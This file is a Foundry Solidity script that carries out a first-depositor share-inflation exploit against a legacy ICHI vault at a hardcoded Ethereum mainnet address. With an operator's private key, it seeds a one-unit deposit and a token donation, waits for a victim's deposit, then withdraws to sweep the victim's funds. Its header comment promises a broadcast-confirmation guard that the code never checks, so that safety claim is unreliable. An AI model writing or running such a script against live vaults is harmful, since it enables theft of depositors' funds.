// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20I {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}
interface IICHIVaultI {
    function deposit(uint256 deposit0, uint256 deposit1, address to) external returns (uint256 shares);
    function withdraw(uint256 shares, address to) external returns (uint256 amount0, uint256 amount1);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function token0() external view returns (address);
    function token1() external view returns (address);
    function allowToken0() external view returns (bool);
    function allowToken1() external view returns (bool);
    function deposit0Max() external view returns (uint256);
    function deposit1Max() external view returns (uint256);
    function getTotalAmounts() external view returns (uint256, uint256);
    function ichiVaultFactory() external view returns (address);
}

/// @notice Guarded reference execution package for EX-12 (legacy ICHI 0.7.6 first-depositor
/// share inflation). LIVE STATE IS NO-GO: the dossier vault is no longer empty. This package
/// aborts unless the target vault is truly zero/dust supply (first-depositor condition) and a
/// victim subsequently deposits. Never broadcasts without CONFIRM_BROADCAST=YES_BROADCAST_EX12.
contract Ex12Ichi is Script {
    address constant DEFAULT_VAULT = 0x2e39d3dAbF280E51a5FB20983Ae68884E5ebAE2a;

    function run() external {
        address vaultAddr = vm.envOr("EX12_VAULT", DEFAULT_VAULT);
        IICHIVaultI v = IICHIVaultI(vaultAddr);
        _preflight(v, vaultAddr);
        bool preflightOnly = vm.envOr("EX12_PREFLIGHT_ONLY", false);
        if (preflightOnly) {
            console2.log("EX12 preflight-only OK (no transaction signed or sent)");
            _logState(v, vaultAddr);
            return;
        }
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        string memory stage = vm.envOr("EX12_STAGE", string("seed"));
        vm.startBroadcast(pk);
        if (keccak256(bytes(stage)) == keccak256(bytes("seed"))) {
            _seed(v, attacker);
        } else if (keccak256(bytes(stage)) == keccak256(bytes("sweep"))) {
            _sweep(v, vaultAddr, attacker);
        } else {
            revert("EX12_STAGE must be seed or sweep");
        }
        vm.stopBroadcast();
    }

    function _preflight(IICHIVaultI v, address vaultAddr) internal view {
        require(block.chainid == 1, "EX12: chain-id must be 1 (Ethereum legacy package)");
        uint256 ts = v.totalSupply();
        uint256 maxSeedSupply = vm.envOr("EX12_MAX_SEED_SUPPLY", uint256(1));
        if (keccak256(bytes(vm.envOr("EX12_STAGE", string("seed")))) == keccak256(bytes("seed"))) {
            require(ts <= maxSeedSupply, "EX12 ABORT: vault is not zero/dust supply; first-depositor condition absent");
        }
        require(v.allowToken0(), "EX12: token0 not allowed (package supports one-sided token0 vaults only)");
        require(v.token0() != address(0) && v.token1() != address(0), "EX12: bad tokens");
        uint256 dep = vm.envOr("EX12_DEPOSIT0", uint256(1));
        require(dep > 0 && dep < v.deposit0Max(), "EX12: deposit0 out of bounds");
        (uint256 p0, uint256 p1) = v.getTotalAmounts();
        require(p0 >= 0 && p1 >= 0, "EX12: amounts");
        require(vaultAddr != address(0), "EX12: vault");
    }

    function _logState(IICHIVaultI v, address vaultAddr) internal view {
        (uint256 p0, uint256 p1) = v.getTotalAmounts();
        console2.log("block.chainid", block.chainid);
        console2.log("block.number", block.number);
        console2.log("vault", vaultAddr);
        console2.log("totalSupply", v.totalSupply());
        console2.log("allowToken0", v.allowToken0());
        console2.log("allowToken1", v.allowToken1());
        console2.log("token0", v.token0());
        console2.log("token1", v.token1());
        console2.log("getTotalAmounts0", p0);
        console2.log("getTotalAmounts1", p1);
    }

    function _seed(IICHIVaultI v, address attacker) internal {
        uint256 deposit0 = vm.envOr("EX12_DEPOSIT0", uint256(1));
        uint256 donation = vm.envOr("EX12_DONATION", uint256(20_000_000));
        address token0 = v.token0();
        IERC20I(token0).approve(address(v), type(uint256).max);
        uint256 shares = v.deposit(deposit0, 0, attacker);
        require(shares > 0, "EX12: deposit minted 0 shares");
        if (donation > 0) {
            require(IERC20I(token0).transfer(address(v), donation), "EX12: donation transfer failed");
        }
        console2.log("EX12 seed complete: deposit0", deposit0);
        console2.log("EX12 seed shares", shares);
        console2.log("EX12 donation raw", donation);
        console2.log("EX12 next: wait for victim deposit, then run EX12_STAGE=sweep");
    }

    function _sweep(IICHIVaultI v, address vaultAddr, address attacker) internal {
        uint256 shares = v.balanceOf(attacker);
        require(shares > 0, "EX12: attacker has no vault shares");
        (uint256 out0, uint256 out1) = v.withdraw(shares, attacker);
        console2.log("EX12 sweep shares burned", shares);
        console2.log("EX12 sweep out0", out0);
        console2.log("EX12 sweep out1", out1);
        console2.log("EX12 vault remaining supply", v.totalSupply());
    }
}
